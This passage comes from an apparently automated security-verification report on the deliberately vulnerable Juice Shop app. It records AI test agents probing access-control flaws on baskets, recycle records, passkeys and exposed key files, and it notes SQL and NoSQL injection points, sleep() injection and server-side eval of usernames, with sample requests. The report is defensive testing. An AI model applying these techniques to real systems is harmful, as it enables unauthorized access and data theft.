- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "Basket read endpoint lacks ownership check; another account can read account-1's basket by id."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-044-1a71a910d9624677-poc.har` · [test details](#details-t-044)

<a id="t-012"></a>
#### 🟨 T-012 · Passkey registration overwrites another user's — routes/passkey.ts:142

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-639 · access control | clear | 2026-12-16 06:37 UTC | [F-012](../assessment/appsec-assessment-juice-shop-standard.html#t-012) |

**Why not confirmed:** Agent's assessment: The finding requires POSTing a valid WebAuthn attestation (register-verify) whose credentialID matches a victim's existing credential id, to trigger the global findOne({where:{credentialID}}) overwrite at passkey.ts:142.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding requires POSTing a valid WebAuthn attestation (register-verify) whose credentialID matches a victim's existing credential id, to trigger the global findOne({where:{credentialID}}) overwrite at passkey.ts:142.

Cross-run key `routes/passkey.ts|CWE-639` · [test details](#details-t-012)

<a id="t-001"></a>
#### 🟨 T-001 · Systemic Attacker-Controlled Owner ID

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided** | 🔴 Critical, unchanged | CWE-639 · access control | not-reviewed | 2026-12-16 06:38 UTC | [F-001](../assessment/appsec-assessment-juice-shop-standard.html#t-001) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 4 | `POST /rest/memories` | account-1 | 400, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories

the agent said: "Memories created by one account are readable by any other account via GET /rest/memories since UserId is attacker-controlled and listing has no owner filter"
```

</details>

Cross-run key `routes/memory.ts|CWE-639` · files: `evidence/T-001-poc.har` · [test details](#details-t-001)

<a id="t-004"></a>
#### 🟨 T-004 · Basket resources not bound to the caller · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided** | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-16 06:42 UTC | [F-004](../assessment/appsec-assessment-juice-shop-standard.html#t-004) |

**Why not confirmed:** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| 7 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| 12 | `GET /rest/basket/2` | account-2 | 200, 793 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "GET /rest/basket/:id returns another user's basket since the lookup uses only the id with no owner check."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-004-14cdce65acceae2e-poc.har` · [test details](#details-t-004)

#### 🟨 T-004 · Basket resources not bound to the caller · variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-16 06:45 UTC | [F-004](../assessment/appsec-assessment-juice-shop-standard.html#t-004) |

**Why not confirmed:** No proof: only account-1 sent requests; the comparison with another account is missing.

- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **8** | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| **9** | `POST /api/BasketItems` | account-1 | 401, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-004-a2e5f00c49156f6b-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 2** (owner reads its record) · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```http
GET /rest/basket/1 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 1
/data/UserId: 1
/data/Products/0/id: 1
/data/Products/0/BasketItem/id: 1
/data/Products/1/id: 2
/data/Products/1/BasketItem/id: 2
/data/Products/2/id: 3
```

**Normal request · step 8** (owner creates the record) · `POST /api/BasketItems` as account-1 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":1,"quantity":"vrf20fe2ac0a80ebcec"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"You can order only up to 5 items of this product."}
```

**Normal request · step 9** (owner creates the record) · `POST /api/BasketItems` as account-1 → 401, 30 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":1,"quantity":1,"marker":"vrf20fe2ac0a80ebcec"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

{'error' : 'Invalid BasketId'}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "PUT /api/BasketItems/:id lets a user move items into another user's basket by setting BasketId, without ownership check."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-004-a2e5f00c49156f6b-poc.har`

<a id="t-056"></a>
#### 🟨 T-056 · Recycle records readable by id without authentication — server.ts:418

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-16 06:52 UTC | [F-056](../assessment/appsec-assessment-juice-shop-standard.html#t-056) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

- **Deviation:** the owner created its own test resource with POST /api/Recycles, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Recycles` | account-1 | 201, 209 bytes |
| **3** | `GET /api/Recycles/10` | account-1 | 200, 211 bytes |
| **5** | `GET /api/Recycles/10` | anonymous | 200, 211 bytes |
| **6** | `GET /api/Recycles/10` | account-2 | 200, 211 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-056-81a3cb7d2ce97b5b-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 2** (owner creates the record) · `POST /api/Recycles` as account-1 → 201, 209 bytes

```http
POST /api/Recycles HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"RecycleId":1,"quantity":1,"isPickup":true,"address":"vrf60d0cc1666a4ef96","date":"2026-12-16"}

HTTP/1.1 201 Created
location: /api/Recycles/10
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":10,"quantity":1,"isPickup":true,"date":"2026-12-16T00:00:00.000Z","updatedAt":"2026-12-16T06:50:40.935Z","createdAt":"2026-12-16T06:50:40.935Z","UserId":null,"AddressId":null}}
```

**Normal request · step 3** (owner reads its record) · `GET /api/Recycles/10` as account-1 → 200, 211 bytes

```http
GET /api/Recycles/10 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":null,"AddressId":null,"id":10,"quantity":1,"isPickup":true,"date":"2026-12-16T00:00:00.000Z","createdAt":"2026-12-16T06:50:40.935Z","updatedAt":"2026-12-16T06:50:40.935Z"}]}
```

**Attack · step 6** (another account reads the owner's record) · `GET /api/Recycles/10` as account-2 → 200, 211 bytes

```text
Compared with the normal request in step 3: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /api/Recycles/10 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":null,"AddressId":null,"id":10,"quantity":1,"isPickup":true,"date":"2026-12-16T00:00:00.000Z","createdAt":"2026-12-16T06:50:40.935Z","updatedAt":"2026-12-16T06:50:40.935Z"}]}
```

**Control · step 5** (without login) · `GET /api/Recycles/10` as anonymous → 200, 211 bytes

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":null,"AddressId":null,"id":10,"quantity":1,"isPickup":true,"date":"2026-12-16T00:00:00.000Z","createdAt":"2026-12-16T06:50:40.935Z","updatedAt":"2026-12-16T06:50:40.935Z"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Recycles/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Recycles/:id

the agent said: "A recycle record owned by account-1 is readable by id without authentication and by account-2, proving no authorization check."
verdict not accepted: the owner's read does not show the marker
verdict not accepted: the owner's read does not show the marker
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-056-81a3cb7d2ce97b5b-poc.har` · [test details](#details-t-056)

<a id="t-057"></a>
#### 🟨 T-057 · Encryption key directory served without authentication — server.ts:301

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-16 06:53 UTC | [F-057](../assessment/appsec-assessment-juice-shop-standard.html#t-057) |

**What the test showed:** Missing authorization not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 8, identical as compared in code (step 9).
- ✓ **Control:** random path next to it, without login: 404 (step 10), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-057; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /encryptionkeys/` | anonymous | 200, 7915 bytes |
| 5 | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **8** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **9** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **10** | `GET /encryptionkeys/vrfd8a015940e493fd7` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-057-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept.

```text
Test agent's account: An unauthenticated client can retrieve files from the server's encryption-key directory via GET /encryptionkeys/:file. The response to a signed-in account and to a request with no credentials at all are identical (200, same content), while a neighboring random path under the same prefix returns 404 for the same unauthenticated client, showing the 200 is not simply 'any path returns 200' but a rea…
```

**Normal request · step 8** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Signed-in account-1 requests the key file and receives it (200).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 9** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: The identical request sent with no credentials at all returns the same 200 content.
⟦200⟧: key file served without any credentials
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 ⟦200⟧ OK

[binary body]
```

**Control · step 10** · `GET /encryptionkeys/vrfd8a015940e493fd7` as anonymous → 404, 1074 bytes

```text
Test agent: A random, non-existent path under the same prefix, requested without credentials, returns 404 — ruling out a blanket 20…
⟦404⟧: control path confirms the route is not globally permissive
```

```http
GET /encryptionkeys/vrfd8a015940e493fd7 HTTP/1.1

HTTP/1.1 ⟦404⟧ Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "The /encryptionkeys/:file route serves key files without requiring authentication, exposing them identically to an authenticated account and to unauthenticated requests, unlike a neighboring random path."
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-057-exchanges.json`, `evidence/T-057-poc.har` · [test details](#details-t-057)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-005"></a>
<details>
<summary>T-005 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/search
  hypothesis: q is concatenated unescaped into SQL LIKE query; control-character probe to check for syntax-breaking
    behavior before marker test.
```

**Test agent's explanation** (not proof)

```text
Error-probe controls show a stable behavioral split: unescaped single-quote breaks the SQL query (engine_error, HTTP 500) reproducibly across two trials, while the balanced-quote counterpart and all double-quote/backtick controls return 200 with no engine error, matching sequelize.query string concatenation of q at search.ts:23 with only length truncation. This proves q is interpolated unescaped into the SQL statement and attacker-controlled syntax reaches the SQL engine.
```

**Other observations** (not verified)

```text
Single-quote control consistently triggers a 500 engine error; its escaped counterpart and all double-quote/backtick controls return 200, confirming unescaped interpolation of q into the SQL query.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<details>
<summary>T-005 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>

<details>
<summary>T-005 · variant variant-003: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/user/login
  hypothesis: The email field is concatenated unsanitized into raw SQL; probing for syntax-breaking control characters
    to confirm injection before further steps.
```

**Test agent's explanation** (not proof)

```text
Control-character probe shows unescaped single-quote in the email field breaks the SQL query (500 engine error), while balanced/escaped quote controls and double-quote/backtick controls return normal 401 responses, confirming raw string interpolation without sanitization at the login query sink, consistent with routes/login.ts:34.
```

**Other observations** (not verified)

```text
Single quote in email consistently (2/2) triggers a 500 engine error (SQL break) while its balanced double-quote counterpart and all other metacharacter controls return normal 401 responses, confirming unsanitized string interpolation into the SQL query.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<details>
<summary>T-011 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/track-order/:id
  hypothesis: id is concatenated unescaped into a MarsDB $where JS predicate (this.orderId === '${id}'), allowing
    quote-breakout to alter the boolean result independent of actual orderId match.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: The route concatenates the path id unescaped into a MarsDB $where predicate (this.orderId === '${id}'), confirmed by source read (step 1). A boolean-injection plan was accepted and executed (step 5), but the baseline id did not match any real order, so the find() query returned zero rows for every variant, and the response fell back to echoing the literal input (result.data[0] = {orderId: id}). As a result all four true/false control pairs only differed by the literal payload text reflected back, not by any database-evaluated truth value: the proof_feedback confirmed the true and false controls did not yield a stable two-class split tied to query evaluation. No real order id was available to use as a baseline that actually matches a record, so a genuine boolean signal from $where evaluation could not be obtained within the remaining budget. The configuration flag state (reflectedXssChallenge on/off) was also never independently confirmed. Given the exhausted control budget and lack of a valid baseline record, the injection cannot be confirmed or ruled out from the available evidence. Earlier proof attempt was not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 5)
```

**Other observations** (not verified)

```text
Source at routes/trackOrder.ts:18 builds $where as `this.orderId === '${id}'` with id only truncated/sanitized depending on reflectedXssChallenge flag, consistent with the finding.
All quote-breakout control variants returned identical length (78 bytes) differing only in reflected literal text, because no backing order record existed to distinguish true/false predicate evaluation.
No test resource (a real order id) was available to construct a baseline that would let a true vs false predicate change the match count observably.
Experiment without proof: the complementary true predicates did not produce the same observation
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 6 (observed). Baseline request with id 'vrfcf9307c3-baseline' (no matching real order) returns the fallback echo {orderId: id}, length 64 - confirms no real order with this id exists in the DB.
QA interpretation from review 1. Step 16 (open). experiment tool flagged that complementary true predicates did not produce consistent/matching observations, indicating the boolean test as constructed does not establish either confirmation or a valid negative result.
QA interpretation from review 2. Step 5 (open). Boolean plan accepted but baseline id did not match any real order; find() returned zero rows for all four controls, so observed differences only reflect the fallback echo of literal payload text rather than $where evaluation, leaving the injection hypothesis untested.
QA interpretation from review 2. Step 17 (open). proof_feedback rejected the experiment because true/false controls did not answer differently, confirming no valid negative or positive result was established from step 5.

All boolean-control requests used a baseline id ('vrfcf9307c3-baseline') that never matches a real order, so find() always returns zero rows and the handler always falls back to echoing the literal input text. The four payload variants therefore differ only in reflected payload text, never in actual $where evaluation outcome (row count stayed at the same fallback branch for all of them), so no genuine boolean signal was obtained and the inconclusive verdict is the only outcome this test could support.
Follow-up question: Is there a seeded account/order id reachable through available identities or source data that could serve as a baseline matching a real order row, so a true predicate preserves the one-row match and a false predicate drops it to zero, yielding an actual database-evaluated boolean signal?

The reflectedXssChallenge flag's runtime default/state was never checked via check_prerequisite or read_context; the report infers it only from response byte-length similarity across payloads, which is not a valid substitute for confirming which code branch (sanitize vs truncate) is active.
Follow-up question: Can check_prerequisite or read_context be used to confirm the active state of reflectedXssChallenge before any further conclusion is drawn about this route's exploitability?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated unsanitized into a MarsDB $where JS predicate, allowing sleep() injection to delay
    the response when noSqlCommandChallenge truncation applies instead of Number() coercion.
- step: 10
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated unsanitized into MarsDB $where JS predicate 'this.product == ' + id, so a boolean
    predicate appended with && controls query truth value, visible as empty vs nonempty reviews array.
- step: 24
  path: /rest/products/:id/reviews
  hypothesis: If id is concatenated unsanitized into the $where predicate as a quoted string context, a boolean
    predicate appended after closing the quote should split true/false responses; this tests the second declared
    context required for a negative verdict.
```

**Test agent's explanation** (not proof)

```text
Two independent boolean injection experiments in different syntactic contexts (bare numeric predicate and quote-closed string predicate) were run against the id path parameter of GET /rest/products/:id/reviews, each with true/false controls repeated twice plus negated-form controls. In every case, both the true and false predicate variants produced identical empty results (length 30), indistinguishable from each other, while the plain numeric baseline (id=1) returned a populated response (length 395). This uniform empty response regardless of predicate truth value is consistent with Number(req.params.id) coercing the crafted strings to NaN, matching the behavior described for the noSqlCommandChallenge-disabled branch in the source (routes/showProductReviews.ts:36), rather than with unsanitized concatenation into a live $where JS predicate. No behavioral split tied to injected predicate truth value was observed in either context, so attacker control over the $where expression could not be demonstrated at runtime.
```

**Other observations** (not verified)

```text
Baseline id=1 returns 395-byte populated review list.
All crafted true/false/negated predicate variants in both numeric and quoted-string contexts return identical 30-byte empty responses, with no split between true and false forms.
This matches expected Number()-coercion-to-NaN behavior (challenge-disabled path) rather than live JS predicate evaluation.
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 3 (observed). Baseline numeric id=1 returns real review data (2 rows), establishing a working, non-empty reference response.
QA interpretation from review 1. Step 4 (observed). sleep(2000)-injected id returns in ~6ms with empty data, showing no DoS/time-blocking effect from the injected predicate in this run.
QA interpretation from review 1. Step 12 (open). True boolean predicate appended to id returns empty data identical to the false predicate, leaving open whether this reflects Number()-coercion (flag off) or a flawed test signal; not yet corroborated by an independent flag check or a second predicate context.
QA interpretation from review 1. Step 21 (open). Harness flagged the boolean experiment as unable to support a verdict because true predicates yielded no distinguishing signal; remains open whether a corrected signal/template or an independent configuration read would resolve this.

The runtime value of noSqlCommandChallenge was never directly checked. GET /rest/admin/application-configuration is a reachable unauthenticated route in this component that may disclose challenge-enabled state. All boolean-predicate attempts (steps 11-20) returned identical empty results for true and false forms, matching what Number(req.params.id) yielding NaN would produce for any non-numeric id, i.e. consistent with the challenge being disabled rather than a failed test design.
Follow-up question: Can you query GET /rest/admin/application-configuration or an equivalent exposed route to read the current value of noSqlCommandChallenge, corroborating the behavioral inference that the flag is disabled?

The uniform empty response across numeric-true, numeric-false, and inequality-negated predicates (steps 11-20) is treated purely as 'proof missing' but is itself informative: no behavioral split tied to predicate truth value across multiple phrasings. That is consistent evidence toward a negative result in the Number()-coercion branch, provided a second declared context (e.g. quoted-string predicate) is also run, since citations for a negative verdict require boolean experiments in at least two contexts.
Follow-up question: Can you run one additional boolean pair using a quoted-string predicate template against id, so the two required contexts for a negative verdict are satisfied and can be cited together?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<details>
<summary>T-033 · variant variant-003: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/{id}/reviews
  hypothesis: The id path parameter is concatenated unsanitized into a MarsDB $where JS predicate 'this.product
    == ' + id, allowing injection of arbitrary JS boolean expressions when noSqlCommandChallenge is enabled.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: step 2 precedes every plan; cite the controls of declared experiments. Agent's claim: The id parameter was tested with quote-closing JS predicates intended to split true/false MarsDB $where conditions. Both baseline, true-predicate, and false-predicate controls returned identical empty result sets (length 30, data:[]) across two repeated rounds (steps 6-15). This indicates the injected string was not reaching the $where clause as raw JS (as it would if noSqlCommandChallenge were enabled and trunc() applied) - instead it is consistent with Number() being applied to the id (challenge flag off), turning any quote-containing string into NaN and always yielding an empty result regardless of the predicate's truth value. No behavioural difference between true and false controls was observed, so the two classes did not split as required for boolean injection proof. The current server configuration does not expose the vulnerable path for this input.
```

**Other observations** (not verified)

```text
Baseline id=1 returns 395-byte review list; any quote-containing id (true or false predicate) returns empty data:[] uniformly, consistent with Number() coercion to NaN rather than raw $where JS concatenation.
This suggests noSqlCommandChallenge flag is currently off in this deployment, so the vulnerable code path (utils.trunc concatenation) is not active for unauthenticated requests.
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-083"></a>
<details>
<summary>T-083: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/reviews
  hypothesis: id field accepts an object operator selector matching the review, proving no type check on selector
    input
- step: 11
  path: /rest/products/reviews
  hypothesis: id field accepts an object operator selector ($in) that matches the same review as the literal id,
    proving no type check and operator injection into findOne/update selector
```

**Test agent's explanation** (not proof)

```text
The error-probe control (steps 6-9) found no engine-error asymmetry for $regex metacharacters, so the control-character probe did not confirm operator injection. The subsequent boolean $in control plan (step 11) could not be executed because this finding's write marker requirement (VER-014) conflicts with the generated $in/$nin control bodies, which do not carry the marker vrf0232c371 and cannot be modified without breaking the generated control set (step 12/13 refusal). No successful comparable true/false control pair was obtained, so the behavioural-difference proof for object-valued id selector injection is not established. Evidence collected (source read at step 1, baseline review list at step 2, error-probe controls at steps 6-9) shows only that the id value is passed unvalidated into a MongoDB-style query per source, but no runtime behavioural difference confirming operator-selector matching was observed.
```

**Other observations** (not verified)

```text
Source confirms req.body.id passed directly as _id to findOne/update with no type check (likeProductReviews.ts:25).
Error-probe controls returned 400/404 without any engine_error flag, giving no syntax-break asymmetry.
The $in-based boolean control plan could not be sent because its generated control bodies lack the mandated write marker, and the baseline control was refused under VER-014.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 12, where control 'baseline #1' got no answer
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Control-character probe ($regex break/balance) on the id field showed no engine-error asymmetry (both returned 400/404 consistently), establishing that this particular syntax-breaking probe did not reveal operator-injection behavior.
QA interpretation from review 1. Step 12 (open). The planned boolean $in/$nin control pair could not be executed because the write-marker requirement (VER-014) conflicted with the generated control bodies, leaving the core hypothesis (object-valued id matched as a selector) without a completed true/false comparison.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: Check control-character probe on username input before injection template.
- step: 22
  path: /profile
  hypothesis: 'Stored username #{expr} is eval''d server-side on GET /profile, allowing arithmetic code execution
    via injected expression.'
```

**Test agent's explanation** (not proof)

```text
